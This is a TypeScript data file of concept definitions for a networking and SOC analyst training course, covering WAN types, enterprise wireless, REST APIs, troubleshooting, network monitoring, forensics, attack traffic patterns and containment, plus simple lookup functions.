      whyItMatters: "DHCP spoofing and ARP spoofing are Layer 2 attacks that bypass all Layer 3 security. These switch-level controls are the only defense — and they feed directly into SOC alerting."
    }
  ],

  // Module 110: WAN Technologies
  110: [
    {
      topic: "WAN technology comparison",
      definition: "WAN technologies connect geographically separated sites. Enterprise options include MPLS (dedicated provider circuits), site-to-site VPN (encrypted tunnels over internet), SD-WAN (software-defined overlay), and dedicated leased lines. Each has different cost, performance, security, and reliability characteristics that affect SOC visibility.",
      keyPoints: [
        "MPLS: Provider-managed, reliable, expensive, limited encryption",
        "IPsec VPN: Encrypted tunnel over internet, cost-effective, variable latency",
        "SD-WAN: Intelligent path selection across multiple WAN links",
        "Leased line: Dedicated circuit, highest reliability, highest cost",
        "Internet: Cheapest, least reliable, requires VPN for security"
      ],
      realWorldExample: "Company has MPLS between HQ and branches but uses internet VPN for remote workers. MPLS traffic doesn't traverse public internet (relatively secure). VPN traffic does (encrypted but traverses untrusted networks). SOC monitors VPN logs for failed authentications and unusual connection patterns. MPLS monitoring focuses on availability and performance.",
      whyItMatters: "Different WAN technologies create different security monitoring requirements. VPN logs, MPLS circuit monitoring, and SD-WAN analytics all feed into the SOC differently.",
      fiveW1H: {
        what: "Technologies that connect geographically separated networks: MPLS (provider-managed label switching), IPsec VPN (encrypted tunnels over internet), SD-WAN (software-defined overlay with intelligent path selection), and dedicated leased lines. Each offers different performance, cost, security, and monitoring characteristics.",
        why: "WAN links carry inter-site traffic including replication, email, VoIP, and remote access. Each WAN type has different security exposure. MPLS stays in provider network (no encryption needed). VPN traverses public internet (encryption required). SD-WAN uses multiple paths (complex monitoring). Understanding this determines what SOC monitors and how.",
        who: "Network architects select WAN technologies. ISP/carrier manages MPLS circuits. Security teams manage VPN configurations and certificates. SOC monitors WAN for: tunnel failures, authentication anomalies, traffic volume deviations, and unauthorized connections.",
        when: "WAN monitoring is continuous — tunnel up/down events, authentication logs, and bandwidth utilization are real-time SOC data feeds. WAN failover events trigger SOC alerts because traffic rerouting changes the security profile.",
        where: "WAN telemetry appears in: firewall VPN logs, router interface counters, SD-WAN controller dashboards, MPLS SLA reports, and SIEM WAN-specific correlation rules.",
        how: "Step 1: Identify the WAN technology connecting the affected site. Step 2: Check tunnel status (up/down, authentication state). Step 3: Review traffic patterns for anomalies. Step 4: Verify encryption is active (for VPN). Step 5: Check for unauthorized VPN tunnels or unknown peers."
      },
      domainIntegration: {
        soc: "VPN tunnel events and WAN anomalies are critical SOC alerts — failed auth attempts may indicate credential theft",
        grc: "WAN encryption requirements are mandated by PCI-DSS for cardholder data in transit and HIPAA for health data",
        dataSecurity: "WAN links carry data between sites — encryption strength and key management are data security concerns",
        iam: "VPN authentication logs feed into identity monitoring — unusual VPN access patterns may indicate compromised credentials"
      }
    },
    {
      topic: "Site-to-site VPN concepts",
      definition: "Site-to-site VPNs create encrypted tunnels between network devices (typically firewalls) to securely connect offices over the internet. IPsec handles the encryption (ESP) and authentication (IKE). SOC analysts see VPN tunnel events in firewall logs — tunnel up/down events, authentication failures, and traffic volume anomalies.",
      keyPoints: [
        "IKE Phase 1: Authenticate peers, establish secure channel (ISAKMP SA)",
        "IKE Phase 2: Negotiate encryption for data traffic (IPsec SA)",
        "ESP: Encapsulating Security Payload — encrypts the actual data",
        "Tunnel mode: Entire original packet encrypted (site-to-site standard)",
        "Dead Peer Detection (DPD): Detects when remote site goes offline"
      ],
      realWorldExample: "Firewall log: 'IKE Phase 1 authentication failed from 203.0.113.100'. This could be: expired pre-shared key, certificate expiration, or an attacker attempting to establish a rogue VPN tunnel. Check if 203.0.113.100 is a known branch office IP. If not, this is a potential attack.",
      whyItMatters: "VPN tunnel events are critical SOC data. Failed authentications could indicate credential theft attempts. Sudden tunnel drops could indicate network attacks or link manipulation."
    }
  ],

  // Module 111: Wireless Networks
  111: [
    {
      topic: "Enterprise wireless architecture",
      definition: "Enterprise wireless uses controller-based architecture: lightweight APs handle radio functions while a central Wireless LAN Controller (WLC) manages security policies, roaming, and radio resource management. This centralized approach enables consistent security enforcement and SOC visibility across hundreds of APs.",
      keyPoints: [
        "Lightweight AP: Radio only, no local intelligence",
        "WLC: Central brain — policies, authentication, monitoring",
        "CAPWAP tunnel: AP ↔ WLC communication (control + data)",
        "SSID: Network name — multiple SSIDs for different security levels",
        "802.1X/RADIUS: Enterprise authentication (user credentials, certificates)",
        "Guest SSID: Isolated network for visitors (captive portal)"
      ],
      realWorldExample: "WLC dashboard shows 450 APs, 3,200 connected clients. SSID 'Corp-Secure' uses 802.1X with certificate auth. SSID 'Guest' uses captive portal with internet-only access. SOC monitors for: rogue APs (not managed by WLC), deauth attacks, unauthorized SSIDs, and unusual client behavior patterns.",
      whyItMatters: "Wireless is the most exposed attack surface — signals extend beyond building walls. Enterprise wireless architecture provides centralized security and monitoring that SOC depends on.",
      fiveW1H: {
        what: "Controller-based wireless architecture where lightweight APs handle radio functions and a central WLC manages security, roaming, and radio resources. CAPWAP tunnels connect APs to the WLC. Multiple SSIDs serve different security levels (corporate 802.1X, guest captive portal). This centralized model enables consistent policy enforcement across all APs.",
        why: "Wireless signals propagate beyond physical building boundaries — making wireless the most exposed attack surface. Without centralized management, each AP is an independent security risk. WLC-based architecture provides: consistent policy enforcement, rogue AP detection, centralized logging for SOC, and coordinated incident response.",
        who: "Wireless engineers configure and maintain WLC and APs. Security teams define wireless policies (authentication, encryption, guest access). SOC monitors wireless events: rogue AP alerts, deauth attacks, unauthorized SSID broadcasts. Users connect via SSIDs configured for their role.",
        when: "Wireless monitoring is continuous — rogue AP scans run 24/7. Authentication events are logged in real-time. Deauth attack detection triggers immediately. Guest network isolation is enforced constantly. Wireless incidents are common during conferences and events (many devices, rogue hotspots).",
        where: "Wireless telemetry appears in: WLC logs and dashboard, RADIUS authentication logs, SIEM wireless event correlation, rogue AP detection reports, and RF spectrum analysis tools.",
        how: "Step 1: Check WLC for rogue AP alerts (any unknown BSSIDs?). Step 2: Verify corporate SSID is using proper encryption (WPA3/WPA2-Enterprise). Step 3: Confirm guest SSID is properly isolated from corporate network. Step 4: Review authentication logs for failures. Step 5: Check for deauth frame floods (potential DoS attack)."
      },
      domainIntegration: {
        soc: "Rogue AP alerts and deauth attacks are wireless-specific SOC events requiring immediate triage",
        grc: "PCI-DSS requires quarterly wireless scans for unauthorized APs in cardholder data environments",
        dataSecurity: "Wireless encryption (WPA3) protects data in transit over the air — weak encryption exposes all wireless traffic",
        iam: "802.1X wireless authentication ties network access to user identity — enables role-based VLAN assignment"
      }
    },
    {
      topic: "Rogue AP detection",
      definition: "A rogue AP is an unauthorized wireless access point connected to the enterprise network. It could be: an employee's personal hotspot bridging corporate and personal networks, or an attacker's evil twin AP designed to steal credentials. Enterprise WLCs scan for rogues continuously — any AP not in the managed inventory is flagged.",
      keyPoints: [
        "Rogue AP: Unauthorized AP on corporate network — bypasses all security",
        "Evil twin: Attacker AP mimicking corporate SSID to intercept traffic",
        "Rogue detection: WLC APs scan channels between serving clients",
        "Classification: Rogue on wire (critical), rogue not on wire (lower risk)",
        "Containment: WLC sends deauth frames to rogue's clients"
      ],
      realWorldExample: "WLC alert: Rogue AP detected on SSID 'Free-WiFi' near conference room, connected to switch port Gi1/0/35. OUI lookup: Apple device. Investigation: Employee plugged personal MacBook into wall jack and enabled internet sharing. All conference room traffic routed through their laptop — potential data exposure. Port security would have prevented this.",
      whyItMatters: "Rogue APs are the easiest way to bypass network security — plug in a $30 device and create an unmonitored entry point. Rogue detection and containment are essential SOC capabilities."
    }
  ],

  // Module 112: Network Automation & APIs
  112: [
    {
      topic: "REST API fundamentals",
      definition: "REST APIs allow programmatic interaction with network devices using HTTP methods (GET, POST, PUT, DELETE). Modern network devices expose management APIs that enable automated configuration, monitoring, and integration with security tools. SOC platforms use APIs extensively to query devices, collect telemetry, and execute containment actions.",
      keyPoints: [
        "GET: Retrieve information (show commands equivalent)",
        "POST: Create new resources (add firewall rule)",
        "PUT: Update existing resources (modify ACL)",
        "DELETE: Remove resources (remove route)",
        "Authentication: API keys, tokens, or OAuth2",
        "Response format: JSON (most common) or XML"
      ],
      realWorldExample: "SOAR playbook: When SIEM detects compromised host, automatically call firewall API: POST /api/rules {\"action\": \"deny\", \"source\": \"10.50.3.22\", \"destination\": \"any\"}. Firewall adds block rule in seconds — no human intervention needed. Previously this took 15 minutes to do manually during an active incident.",
      whyItMatters: "API-driven network automation enables real-time incident response. SOC can quarantine hosts, block IPs, and collect evidence through APIs in seconds instead of minutes.",
      fiveW1H: {
        what: "Programmatic interfaces (REST APIs) that allow software to interact with network devices using HTTP methods (GET/POST/PUT/DELETE). Modern switches, routers, firewalls, and security tools expose APIs that replace manual CLI operations. Responses are typically JSON-formatted structured data.",
        why: "Manual incident response is too slow — by the time an analyst logs into a firewall and types a block rule, the attacker has moved laterally. API-driven automation enables sub-second containment. SOAR platforms orchestrate dozens of API calls across multiple tools in a single playbook execution.",
        who: "Network developers build automation scripts. Security engineers create SOAR playbooks. SOC analysts trigger automated responses via SOAR. Platform teams maintain API credentials and access controls. Every modern security role touches APIs.",
        when: "APIs are called during: automated incident response (block host, isolate VLAN), scheduled compliance checks (verify configurations), real-time monitoring (query device status), and forensic investigation (collect evidence programmatically).",
        where: "APIs are exposed by: firewalls (Palo Alto, Fortinet), switches/routers (Cisco DNA Center, Meraki), SIEM (Splunk, Elastic), EDR (CrowdStrike, SentinelOne), cloud platforms (AWS, Azure), and SOAR orchestrators.",
        how: "Step 1: Authenticate to the device API (API key, token, OAuth2). Step 2: Send HTTP request (GET to query, POST to create). Step 3: Parse JSON response for relevant data. Step 4: Process results or trigger next action. Step 5: Log all API actions for audit trail."
      },
      domainIntegration: {
        soc: "SOAR playbooks use APIs to automate containment — block IPs, isolate hosts, collect evidence in seconds",
        grc: "API-based compliance checks automate configuration auditing across hundreds of devices",
        dataSecurity: "APIs enable automated DLP response — quarantine files, revoke access, notify data owners programmatically",
        iam: "API authentication and authorization must be secured — compromised API keys = full device control"
      }
    },
    {
      topic: "JSON and data formats",
      definition: "JSON (JavaScript Object Notation) is the standard data format for network APIs and security tools. It uses key-value pairs and nested objects to represent structured data. SOC analysts encounter JSON in API responses, SIEM events, and configuration exports. Being able to read and parse JSON is a practical skill for modern security operations.",
      keyPoints: [
        "Key-value pairs: {\"hostname\": \"SW-CORE-01\", \"uptime\": 45}",
        "Nested objects: {\"interface\": {\"name\": \"Gi0/1\", \"status\": \"up\"}}",
        "Arrays: {\"vlans\": [10, 20, 30, 100]}",
        "Null: Indicates missing/unknown value",
        "API responses always return JSON — must be parsed for useful data"
      ],
      realWorldExample: "API query to switch: GET /api/interfaces. Response: {\"interfaces\": [{\"name\": \"Gi0/1\", \"status\": \"up\", \"vlan\": 10, \"mac_count\": 1}, {\"name\": \"Gi0/2\", \"status\": \"down\", \"vlan\": 20, \"mac_count\": 0}]}. Parse this to find all up interfaces with unexpected VLAN assignments or unusual MAC counts.",
      whyItMatters: "Every modern security tool speaks JSON. SIEM events, threat intel feeds, API responses, and automation scripts all use JSON. Reading it fluently saves time on every investigation."
    }
  ],

  // Module 113: Network Troubleshooting
  113: [
    {
      topic: "Troubleshooting methodology",
      definition: "Systematic troubleshooting follows a structured approach: identify the problem, gather information, analyze and isolate, implement a fix, verify the fix, and document. This methodology is identical to SOC investigation workflows — both require evidence-based, systematic approaches rather than guesswork.",
      keyPoints: [
        "Step 1: Define the problem (what exactly isn't working?)",
        "Step 2: Gather information (logs, configs, user reports)",
        "Step 3: Analyze (compare against known-good baseline)",
        "Step 4: Isolate (narrow to specific component/layer)",
        "Step 5: Implement fix (make one change at a time)",
        "Step 6: Verify (confirm fix resolves the issue)",
        "Step 7: Document (for knowledge base and audit trail)"
      ],
      realWorldExample: "Ticket: 'Users in Building B cannot access email.' Step 1: Only Building B, all users, email only. Step 2: Building B uses VLAN 30, email server is 10.10.100.5. Step 3: Ping from VLAN 30 to server fails. Ping to gateway succeeds. Step 4: Issue is between Building B core switch and server VLAN. Step 5: Found ACL blocking TCP 993 (IMAP) — recently added by mistake. Step 6: Removed ACL entry, email works. Step 7: Documented in change log.",
      whyItMatters: "Random troubleshooting wastes time and risks making problems worse. SOC investigations follow the same disciplined approach — define, gather, analyze, isolate, fix, verify, document.",
      fiveW1H: {
        what: "A structured, evidence-based approach to identifying and resolving network issues. The 7-step methodology (Define → Gather → Analyze → Isolate → Fix → Verify → Document) ensures systematic investigation. This is identical to SOC incident investigation workflows — both require disciplined, repeatable processes.",
        why: "Random troubleshooting misses root causes, wastes time, and can make problems worse. A systematic approach ensures: nothing is overlooked, changes are controlled (one at a time), fixes are verified before closing, and documentation enables knowledge sharing. This methodology is directly transferable to security incident investigation.",
        who: "Network engineers apply this methodology to connectivity issues. SOC analysts apply the same methodology to security incidents. Help desk uses simplified versions for tier-1 triage. All levels benefit from systematic approaches.",
        when: "Applied to every network issue and security incident — from simple connectivity problems to complex multi-site outages. The methodology scales: minor issues may skip documentation, critical incidents require all 7 steps with formal documentation.",
        where: "Troubleshooting data comes from: CLI diagnostic tools, switch/router logs, SIEM events, NMS dashboards, user reports, and configuration management databases. Documentation goes into: ticketing systems, knowledge bases, and post-incident reports.",
        how: "Step 1: User says 'email is down' → refine: 'IMAP on port 993 from VLAN 30 to 10.10.100.5 times out'. Step 2: Gather ping, traceroute, ACL logs. Step 3: Compare against working VLANs. Step 4: Isolate to L3 ACL on SVI. Step 5: Remove offending ACL entry. Step 6: Test IMAP connectivity. Step 7: Document in change log with root cause."
      },
      domainIntegration: {
        soc: "SOC investigation methodology mirrors network troubleshooting — define, gather, analyze, isolate, contain, verify, document",
        grc: "Documented troubleshooting procedures are required for ISO 27001 incident management and change management audits",
        dataSecurity: "Troubleshooting methodology ensures data integrity — controlled changes prevent accidental exposure during fixes",
        iam: "Access to troubleshooting tools and commands must be role-based — not all analysts need router CLI access"
      }
    },
    {
      topic: "Command-line diagnostic tools",
      definition: "Network diagnostic CLI tools are the first line of investigation for both network troubleshooting and SOC operations. Mastery of ping, traceroute, nslookup, netstat, arp, and show commands on network devices provides the raw data needed to isolate problems and trace attack paths.",
      keyPoints: [
        "ping: Test reachability and measure round-trip time",
        "traceroute: Map the path packets take to a destination",
        "nslookup/dig: Query DNS records and verify resolution",
        "netstat/ss: Show active connections, listening ports, routing table",
        "arp -a: Display ARP cache (IP-to-MAC mappings)",
        "show interfaces: Check port status, errors, utilization on switches/routers"
      ],
      realWorldExample: "SOC investigation: Alert shows internal host communicating with suspicious external IP. Traceroute from that subnet shows traffic taking an unexpected path through an undocumented hop. This could indicate route manipulation. Compare traceroute results against documented network path — if different, escalate as potential routing attack.",
      whyItMatters: "These tools are available on every system and require no special software. SOC analysts use them daily for initial triage before moving to more sophisticated tools."
    }
  ],

  // Module 114: Network Monitoring & Visibility
  114: [
    {
      topic: "Network monitoring architecture",
      definition: "Enterprise network monitoring collects telemetry from every network device to provide visibility into traffic patterns, device health, and security events. The monitoring architecture typically includes: SNMP for device metrics, NetFlow for traffic analysis, syslog for events, and packet capture for deep inspection. All of this data feeds into the SOC's detection capabilities.",
      keyPoints: [
        "SNMP: Device health metrics (CPU, memory, interface utilization)",
        "NetFlow/sFlow: Traffic flow summaries (who talks to whom, how much)",
        "Syslog: Event logs from routers, switches, firewalls",
        "Packet capture: Full packet data for deep analysis (Wireshark, tcpdump)",
        "NMS (Network Management System): Centralized dashboard for all monitoring",
        "All telemetry → SIEM for correlation with security events"
      ],
      realWorldExample: "Monitoring architecture: 500 switches send SNMP metrics every 5 minutes (health), NetFlow every 1 minute (traffic patterns), and syslog in real-time (events). All data flows to NMS for network ops and SIEM for security ops. When SOC detects suspicious traffic in SIEM, they cross-reference with NetFlow for traffic volume and SNMP for device health.",
      whyItMatters: "Network visibility is the foundation of security monitoring. You can't detect what you can't see. A well-designed monitoring architecture ensures SOC has the data needed to detect and investigate threats.",
      frameworks: [
        { name: "CIS Controls", reference: "Control 8 - Audit Log Management" },
        { name: "NIST CSF", reference: "DE.CM - Security Continuous Monitoring" }
      ],
      operationalContext: {
        shiftRelevance: "Monitoring gaps = detection blind spots. SOC must know what's monitored and what isn't",
        analystAction: "When investigating, identify which monitoring data sources cover the affected network segment",
        escalationTrigger: "Monitoring gap discovered in critical network segment = immediate security risk"
      }
    },
    {
      topic: "NetFlow and traffic analysis",
      definition: "NetFlow records summarize network conversations: source/destination IP, ports, protocol, byte count, packet count, and timestamps. Unlike packet captures (which capture everything), NetFlow provides metadata about traffic flows — enough to detect anomalies without the storage overhead of full packet capture.",
      keyPoints: [
        "Flow record: Source IP, Dest IP, Source Port, Dest Port, Protocol, Bytes, Packets",
        "Typical retention: 30-90 days (metadata is small compared to full packets)",
        "Top talkers: Identify highest-volume hosts and applications",
        "Baseline deviation: Compare current flows against historical patterns",
        "Exfiltration detection: Large outbound flows to unusual destinations"
      ],
      realWorldExample: "NetFlow analysis: Host 10.50.3.22 transferred 45 GB to external IP 185.100.87.x over port 443 between 2-4 AM. Normal for this host: < 500 MB/day, business hours only. This is a 90x deviation from baseline during off-hours. High confidence data exfiltration — escalate immediately.",
      whyItMatters: "NetFlow is the primary tool for detecting data exfiltration, C2 beaconing, and lateral movement at network scale. Full packet capture is too expensive for long-term retention, but NetFlow provides enough detail for most investigations."
    },
    {
      topic: "Baseline and anomaly detection",
      definition: "Network baselines establish 'normal' traffic patterns — volume, timing, protocols, and communication pairs. Anomaly detection identifies deviations from this baseline. A host that normally sends 100 MB/day suddenly sending 10 GB at 3 AM is an anomaly worth investigating, even if no signature-based rule triggered.",
      keyPoints: [
        "Baseline components: Volume, timing, protocols, endpoints, direction",
        "Learning period: 2-4 weeks of 'normal' traffic to establish baseline",
        "Statistical anomaly: Deviations beyond 2-3 standard deviations",
        "Behavioral anomaly: New communication pair, new protocol, new timing",
        "False positives: Legitimate changes (new application, backup schedule) trigger anomalies"
      ],
      realWorldExample: "Baseline: DNS server handles 50,000 queries/hour during business hours, 5,000/hour overnight. Alert: DNS server processing 500,000 queries/hour at 1 AM. 100x baseline deviation. Investigation: DNS amplification attack — server is being used as a reflector. Not compromised, but being abused. Block the spoofed source IPs at the firewall.",
      whyItMatters: "Signature-based detection only catches known attacks. Anomaly detection catches unknown threats by identifying behavior that deviates from normal. This is the future of network security monitoring."
    }
  ],

  // Module 115: SOC-Network Integration Capstone
  115: [
    {
      topic: "Network forensics fundamentals",
      definition: "Network forensics is the capture, recording, and analysis of network events to discover the source of security attacks. It combines packet capture analysis, flow data review, log correlation, and timeline reconstruction to build a complete picture of what happened, when, and how. This is where all CCNA knowledge converges with SOC operations.",
      keyPoints: [
        "Evidence sources: Packet captures, NetFlow, firewall logs, IDS alerts, DNS logs",
        "Chain of custody: Preserve evidence integrity for potential legal proceedings",
        "Timeline reconstruction: Map events chronologically across multiple sources",
        "Artifact extraction: Pull IOCs (IPs, domains, hashes) from network evidence",
        "Attribution: Determine source, method, and intent of the attack"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Network Forensics Investigation Flow',
        items: [
          "┌─────────────────────────────────────────────┐",
          "│  NETWORK FORENSICS WORKFLOW                  │",
          "├─────────────────────────────────────────────┤",
          "│                                             │",
          "│  1. DETECT    ──▶ IDS/SIEM alert triggers   │",
          "│  2. CAPTURE   ──▶ Preserve pcap + flows     │",
          "│  3. ANALYZE   ──▶ Protocol dissection        │",
          "│  4. CORRELATE ──▶ Cross-reference with logs  │",
          "│  5. TIMELINE  ──▶ Reconstruct attack chain   │",
          "│  6. EXTRACT   ──▶ IOCs, artifacts, evidence  │",
          "│  7. REPORT    ──▶ Findings + recommendations │",
          "│                                             │",
          "└─────────────────────────────────────────────┘"
        ]
      },
      realWorldExample: "Complete investigation: IDS detects SQL injection (Step 1). Capture: Pull pcap from span port covering web server (Step 2). Analyze: HTTP requests show UNION SELECT payloads from 185.x.x.x (Step 3). Correlate: Firewall log confirms connection, WAF logged but didn't block (Step 4). Timeline: Attack started at 14:32, data exfil at 14:45, C2 callback at 14:50 (Step 5). Extract: Attacker IP, SQLi payloads, exfiltrated database name (Step 6). Report: Detailed incident report with containment recommendations (Step 7).",
      whyItMatters: "Network forensics is the ultimate application of CCNA knowledge in a SOC context. Every concept — OSI model, TCP/IP, routing, switching, ACLs, monitoring — comes together when you investigate a real network-based attack.",
      frameworks: [
        { name: "NIST SP 800-86", reference: "Guide to Integrating Forensic Techniques" },
        { name: "MITRE ATT&CK", reference: "Full kill chain network techniques" },
        { name: "CERT-In", reference: "6-hour mandatory incident reporting" }
      ],
      operationalContext: {
        shiftRelevance: "Every major incident requires network forensics — this is daily SOC work",
        analystAction: "Preserve evidence first, analyze second — never modify original captures",
        escalationTrigger: "Evidence of data exfiltration or active C2 = immediate IR team escalation"
      }
    },
    {
      topic: "Attack traffic patterns",
      definition: "Different attack types produce distinctive network traffic signatures. Reconnaissance generates sequential connection attempts. Brute force shows rapid authentication failures. C2 creates periodic beaconing patterns. Data exfiltration shows large outbound transfers. Recognizing these patterns in flow data and logs is the core skill of network-focused SOC analysis.",
      keyPoints: [
        "Reconnaissance: Sequential IP/port scans — predictable patterns in firewall denies",
        "Brute force: High-volume authentication attempts to single service",
        "C2 beaconing: Regular-interval callbacks (every 60s, 300s, etc.)",
        "Lateral movement: Internal-to-internal connections on admin ports (RDP, SSH, SMB)",
        "Exfiltration: Large outbound data volumes to unusual destinations",
        "DDoS: Volumetric traffic from many sources to single target"
      ],
      realWorldExample: "NetFlow analysis reveals: Host 10.50.3.22 connects to external IP 185.100.87.41 every exactly 300 seconds (5 minutes), transferring 1-2 KB each time. This mathematically precise interval is classic C2 beaconing — no human browses the web at exactly 5-minute intervals. Pull the packet capture: HTTP POST to /api/check with base64-encoded data in the body. Confirmed: C2 communication.",
      whyItMatters: "Automated attacks produce patterns that human traffic doesn't. Recognizing beaconing intervals, scan patterns, and exfiltration volumes from flow data is faster than waiting for signature-based detection."
    },
    {
      topic: "Network containment techniques",
      definition: "When an active attack is confirmed, network containment isolates the threat to prevent further damage. Techniques range from ACL blocks at the firewall to VLAN isolation on the switch to DNS sinkholing. The goal is to contain the attacker without disrupting the entire business — surgical precision, not scorched earth.",
      keyPoints: [
        "Firewall block: Add deny rule for attacker IP or compromised host",
        "VLAN isolation: Move compromised host to quarantine VLAN (no routing)",
        "Port shutdown: Disable switch port of compromised host",
        "DNS sinkhole: Redirect malicious domain to internal server (blocks C2)",
        "Rate limiting: Throttle traffic rather than full block (less disruptive)",
        "Document everything: Every containment action needs timestamp and justification"
      ],
      realWorldExample: "Active C2 detected on host 10.50.3.22 (Finance VLAN). Containment steps: 1) Firewall: DENY 10.50.3.22 → any (block all external comms). 2) Switch: Move port to VLAN 999 (quarantine, no gateway). 3) DNS: Sinkhole the C2 domain company-wide. 4) Preserve: Don't power off — memory forensics needed. 5) Notify: User, manager, IR team. Total time: 4 minutes from detection to full containment.",
      whyItMatters: "Containment speed directly correlates to incident impact. A compromised host contained in 5 minutes causes far less damage than one running for 5 hours. Network-based containment is the fastest option because it doesn't require endpoint access."
    }
  ]
};

Object.assign(conceptDefinitions, itsmConceptDefinitions);
Object.assign(conceptDefinitions, cehConceptDefinitions);
Object.assign(conceptDefinitions, cyberopsConceptDefinitions);
Object.assign(conceptDefinitions, eopsConceptDefinitions);
Object.assign(conceptDefinitions, vaptConceptDefinitions);
Object.assign(conceptDefinitions, blockchainConceptDefinitions);
Object.assign(conceptDefinitions, ccnaMissingConcepts);
Object.assign(conceptDefinitions, ccnaConceptsFundamentals);
Object.assign(conceptDefinitions, ccnaConceptsAdvanced);

export const getConceptDefinition = (moduleId: number, topic: string): ConceptDefinition | undefined => {
  const moduleConcepts = conceptDefinitions[moduleId];
  if (!moduleConcepts) return undefined;
  // Try exact match first
  const exact = moduleConcepts.find(c => c.topic === topic);
  if (exact) return exact;
  // Fall back: no exact match — return undefined (use getConceptByIndex instead)
  return undefined;
};

// Index-based lookup: returns the concept at position `index` for a given module
export const getConceptByIndex = (moduleId: number, index: number): ConceptDefinition | undefined => {
  const moduleConcepts = conceptDefinitions[moduleId];
  if (!moduleConcepts || index < 0 || index >= moduleConcepts.length) return undefined;
  return moduleConcepts[index];
};
